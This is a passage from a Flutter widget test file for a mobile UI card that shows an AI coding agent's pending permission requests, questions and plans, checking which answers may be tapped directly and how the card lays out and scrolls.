    await t.pumpWidget(const SizedBox());
  });

  testWidgets('no input, a null one, an empty one, no command: only opened', (
    t,
  ) async {
    for (final input in <Object?>[
      null,
      <String, Object?>{},
      {'command': ''},
      {'command': null},
      {'file_path': 'notes.md', 'content': 'x'},
    ]) {
      final store = one()
        ..apply(msg(leaveFor(input, ['Allow', 'Deny'], first: 'notes.md')));
      final link = _Link();
      await show(t, store, link);
      expect(find.text('Open request'), findsOneWidget, reason: '$input');
      expect(answerAt(0), findsNothing, reason: '$input');
      expect(answerAt(1), findsNothing, reason: '$input');
      await t.pumpWidget(const SizedBox());
    }
  });

  testWidgets('an answer that begins with Approve is never on the card', (
    t,
  ) async {
    final store = one()
      ..apply(
        msg(
          question(
            sid,
            30,
            ask('r1', 'Run the migration?', ['Approve', 'Not yet']),
          ),
        ),
      );
    final link = _Link();
    await show(t, store, link);
    expect(find.text('Run the migration?'), findsOneWidget);
    expect(find.text('Open request'), findsOneWidget);
    expect(find.text('Approve'), findsNothing);
    expect(answerAt(0), findsNothing);
    expect(answerAt(1), findsNothing);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets(
    'a request keeps its place when one that waited longer turns up',
    (t) async {
      const older = '01JD3Q8Z9X4K2M7N5P6R8S0T0A';
      final store = one()
        ..apply(msg(question(sid, 30, ask('r1', 'Shown first?', ['a', 'b']))));
      final link = _Link();
      await show(t, store, link);
      expect(find.text('Shown first?'), findsOneWidget);

      store
        ..apply(
          msg(
            changes('Global', 40, [
              {'Session': blocked(older, 'older', 41)},
            ]),
          ),
        )
        ..apply(
          msg(
            question(
              older,
              42,
              ask('r0', 'Asked before?', ['a', 'b']),
              ts: 1794300000000,
            ),
          ),
        );
      await t.pump();
      expect(find.text('Shown first?'), findsOneWidget, reason: 'not swapped');
      expect(find.text('Asked before?'), findsNothing);
      expect(find.text('1 more'), findsOneWidget);
      await t.tap(answerAt(1));
      await t.pump();
      expect(link.sent.single, Req.answerQuestion(sid, 'r1', Answer.option(1)));
      await t.pumpWidget(const SizedBox());
    },
  );

  testWidgets('ticks belong to one request', (t) async {
    String many(String request, String prompt) => jsonEncode({
      'request_id': request,
      'prompt': prompt,
      'options': ['red', 'green', 'blue'],
      'multi': true,
      'free_text': false,
      'answered': null,
    });
    final store = one()..apply(msg(question(sid, 30, many('r1', 'Colours?'))));
    final link = _Link();
    await show(t, store, link);
    await t.tap(find.text('☐  green'));
    await t.pump();
    expect(find.text('☑  green'), findsOneWidget);

    store.apply(
      msg(
        question(
          sid,
          31,
          many('r2', 'And for the back?'),
          id: 'q2',
          ts: 1794300009000,
        ),
      ),
    );
    await t.pump();
    await t.pump(settled);
    expect(find.text('And for the back?'), findsOneWidget);
    expect(find.textContaining('☑'), findsNothing);
    expect(link.sent, isEmpty);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('a plan is only opened from the card, never approved on it', (
    t,
  ) async {
    final store = one()
      ..apply(
        msg(
          changes(
            {'Session': sid},
            30,
            [
              {
                'Item': itemJson(
                  id: 'plan_1',
                  seq: 4,
                  kind: 'Plan',
                  body: jsonEncode({'text': '1. Move the stalls\n2. Print'}),
                ),
              },
              {
                'Item': itemJson(
                  id: 'plan_1:ask',
                  seq: 5,
                  kind: 'Question',
                  status: 'Pending',
                  body: ask('r1', 'Ready to go?', ['Approve', 'Keep planning']),
                ),
              },
            ],
          ),
        ),
      );
    final link = _Link();
    await show(t, store, link);
    expect(topLine('blocked has a plan'), findsOneWidget);
    expect(find.text('Open plan'), findsOneWidget);
    expect(find.text('Approve'), findsNothing);
    expect(answerAt(0), findsNothing);
    expect(link.sent, isEmpty);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('answers that are not drawn are named, never just left out', (
    t,
  ) async {
    // five answers: three drawn, the way to the others beside them
    var store = one()
      ..apply(
        msg(
          question(
            sid,
            30,
            ask('r1', 'Which day?', ['Mo', 'Tu', 'We', 'Th', 'Fr']),
          ),
        ),
      );
    await show(t, store, _Link());
    expect(answerAt(2), findsOneWidget);
    expect(answerAt(3), findsNothing);
    expect(find.text('Something else…'), findsOneWidget);
    await t.pumpWidget(const SizedBox());

    // none at all, and no words of his own asked for: still a way to answer
    store = one()
      ..apply(msg(question(sid, 30, ask('r1', 'Tell me when.', []))));
    await show(t, store, _Link());
    expect(find.text('Answer in the chat'), findsOneWidget);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('Always allow, when the agent offers it: its own row, one tap', (
    t,
  ) async {
    final store = one()
      ..apply(msg(leave('git status', ['Allow', 'Always allow', 'Deny'])));
    final link = _Link();
    await show(t, store, link);
    // Allow and Deny side by side; Always under them, apart.
    expect(t.getTopLeft(answerAt(0)).dy, t.getTopLeft(answerAt(2)).dy);
    expect(
      t.getTopLeft(answerAt(1)).dy,
      greaterThan(t.getBottomLeft(answerAt(0)).dy),
    );
    expect(t.getSize(answerAt(1)).height, greaterThanOrEqualTo(44));
    await t.tap(answerAt(1));
    await t.pump();
    await t.pump();
    expect(
      link.sent.single,
      Req.answerQuestion(sid, 'toolu_01ABC', Answer.option(1)),
      reason: 'one tap, no step in between',
    );
    expect(wentText(t), 'Always allow · sent');
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('without Always from the agent there is no such row', (t) async {
    final store = one()..apply(msg(leave('git status', ['Allow', 'Deny'])));
    await show(t, store, _Link());
    expect(find.textContaining('Always'), findsNothing);
    expect(answerAt(2), findsNothing);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets(
    'the next request starts at its top, not where the last was read',
    (t) async {
      addTearDown(t.view.reset);
      t.view
        ..devicePixelRatio = 1
        ..physicalSize = const Size(320, 568);
      String long(String request, String what) => ask(
        request,
        [for (var i = 1; i <= 8; i++) '$what $i wants a place by the door.']
            .join(' '),
        [
          '$what 1 — it came first and has the widest table',
          '$what 2 — it sells the hot drinks the queue is for',
          'Nobody',
        ],
      );
      Object item(String id, int seq, String body, {bool done = false}) => {
        'Item': itemJson(
          id: id,
          seq: seq,
          kind: 'Question',
          status: done ? 'Done' : 'Pending',
          body: done
              ? jsonEncode({
                  ...jsonDecode(body) as Map<String, dynamic>,
                  'answered': {'Option': 2},
                })
              : body,
        ),
      };
      final store = one()
        ..apply(
          msg(
            changes({'Session': sid}, 30, [item('q1', 5, long('r1', 'Stall'))]),
          ),
        );
      await show(t, store, _Link());
      Finder inCard() =>
          find.ancestor(of: card, matching: find.byType(Scrollable)).first;
      double at() => t.state<ScrollableState>(inCard()).position.pixels;
      await t.scrollUntilVisible(answerAt(2), 60, scrollable: inCard());
      await t.pump();
      expect(at(), greaterThan(0), reason: 'read down to its answers');

      // answered; the chat asks the next thing, as long as the first
      store.apply(
        msg(
          changes(
            {'Session': sid},
            31,
            [
              item('q1', 5, long('r1', 'Stall'), done: true),
              item('q2', 6, long('r2', 'Cart')),
            ],
          ),
        ),
      );
      await t.pump();
      await t.pump(settled);
      expect(find.textContaining('Cart 1 wants'), findsOneWidget);
      expect(at(), 0, reason: 'its question is in view before its answers are');
      await t.pumpWidget(const SizedBox());
    },
  );

  testWidgets('leave asked in a shape no rule knows is only opened', (t) async {
    // Codex names no file, an ACP agent has answer names of its own: nothing of what would be
    // allowed is on the card
    for (final (prompt, options) in [
      ('Allow Codex to change files?', ['Accept', 'Decline']),
      ('Allow write_file?', ['Allow once', 'Allow always', 'Reject']),
      ('Run it?', ['No', 'accept for this session']),
      // the question alone says it: the answers may be called anything
      ('Allow write_file?', ['Yes', 'No']),
    ]) {
      final store = one()
        ..apply(msg(question(sid, 30, ask('r1', prompt, options))));
      await show(t, store, _Link());
      expect(find.text(prompt), findsOneWidget, reason: prompt);
      expect(find.text('Open request'), findsOneWidget, reason: prompt);
      for (var i = 0; i < options.length; i++) {
        expect(answerAt(i), findsNothing, reason: '$prompt: ${options[i]}');
      }
      await t.pumpWidget(const SizedBox());
    }
  });

  testWidgets('an Always allow that says what it covers says it on the card', (
    t,
  ) async {
    const covers = 'every Bash command in this folder';
    final store = one()
      ..apply(
        msg(leave('git status', ['Allow', 'Always allow — $covers', 'Deny'])),
      );
    final link = _Link();
    await show(t, store, link);
    expect(find.text('Always allow'), findsOneWidget);
    expect(find.text(covers), findsOneWidget, reason: 'what it covers');
    expect(
      t.getTopLeft(answerAt(1)).dy,
      greaterThan(t.getBottomLeft(answerAt(0)).dy),
      reason: 'still apart, under the two',
    );
    await t.tap(answerAt(1));
    await t.pump();
    await t.pump();
    expect(
      link.sent.single,
      Req.answerQuestion(sid, 'toolu_01ABC', Answer.option(1)),
    );
    expect(wentText(t), 'Always allow · sent');
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('the reason is under the top line exactly when that line is cut', (
    t,
  ) async {
    // at large and at bold text too: the line is measured as it is drawn, arrow and all
    const about = 'sweep the yard by the door';
    final store = one()
      ..apply(
        msg(
          changes(
            {'Session': sid},
            30,
            [
              {
                'Item': {
                  ...itemJson(
                    id: 'call_1',
                    seq: 4,
                    kind: 'ToolCall',
                    body: jsonEncode({
                      'name': 'Bash',
                      'input': {'command': 'sh sweep.sh', 'description': about},
                    }),
                  ),
                  'preview': 'Bash sh sweep.sh',
                },
              },
              {
                'Item': itemJson(
                  id: 'call_1:ask',
                  seq: 5,
                  kind: 'Question',
                  status: 'Pending',
                  body: ask('toolu_01ABC', 'Allow $about?', ['Allow', 'Deny']),
                ),
              },
            ],
          ),
        ),
      );
    addTearDown(t.view.reset);
    addTearDown(t.platformDispatcher.clearAllTestValues);
    t.view.devicePixelRatio = 1;
    for (final bold in [false, true]) {
      t.platformDispatcher.accessibilityFeaturesTestValue =
          FakeAccessibilityFeatures(boldText: bold);
      for (final scale in [1.0, 1.5, 2.0]) {
        t.platformDispatcher.textScaleFactorTestValue = scale;
        t.view.physicalSize = const Size(300, 900);
        await show(t, store, _Link());
        var cut = 0, whole = 0;
        for (var w = 300.0; w <= 900; w += 1) {
          t.view.physicalSize = Size(w, 900);
          await t.pump();
          final line = t.renderObject<RenderParagraph>(
            // the line's own paragraph (its small arrow is one too, inside it)
            find
                .descendant(
                  of: find.byKey(const ValueKey('waits-who')),
                  matching: find.byType(RichText),
                )
                .first,
          );
          final under = find.byKey(const ValueKey('waits-about')).evaluate();
          expect(
            under.isNotEmpty,
            line.didExceedMaxLines,
            reason: 'width $w, scale $scale, bold $bold',
          );
          line.didExceedMaxLines ? cut++ : whole++;
        }
        expect(cut, greaterThan(0), reason: 'scale $scale: some widths cut it');
        expect(whole, greaterThan(0), reason: 'scale $scale: some hold it');
        await t.pumpWidget(const SizedBox());
      }
    }
  });

  testWidgets('a picked file shows at once, without a tap into the box', (
    t,
  ) async {
    await t.pumpWidget(
      CupertinoApp(
        home: CupertinoPageScaffold(
          child: Center(
            child: AskBox(
              hint: 'Ask',
              onSend: (_) async {},
              above: const Text('poster.png'),
            ),
          ),
        ),
      ),
    );
    expect(find.text('poster.png'), findsOneWidget);
    await t.pumpWidget(const SizedBox());
  });

  testWidgets('the small menu keeps to its room and scrolls inside it', (
    t,
  ) async {
    await t.pumpWidget(
      CupertinoApp(
        home: CupertinoPageScaffold(
          child: Center(
            child: SizedBox(
              width: 248,
              child: FloatMenu<int>([
                for (var i = 0; i < 12; i++) FloatItem(i, 'Manager $i'),
              ], maxHeight: 200),
            ),
          ),
        ),
      ),
    );
    final menu = find.byType(FloatMenu<int>);
    expect(t.getSize(menu).height, lessThanOrEqualTo(200));
    expect(find.text('Manager 0'), findsOneWidget);
    await t.scrollUntilVisible(
      find.text('Manager 11'),
      80,
      scrollable: find.descendant(of: menu, matching: find.byType(Scrollable)),
    );
    expect(find.text('Manager 11'), findsOneWidget);
    await t.pumpWidget(const SizedBox());
  });
}
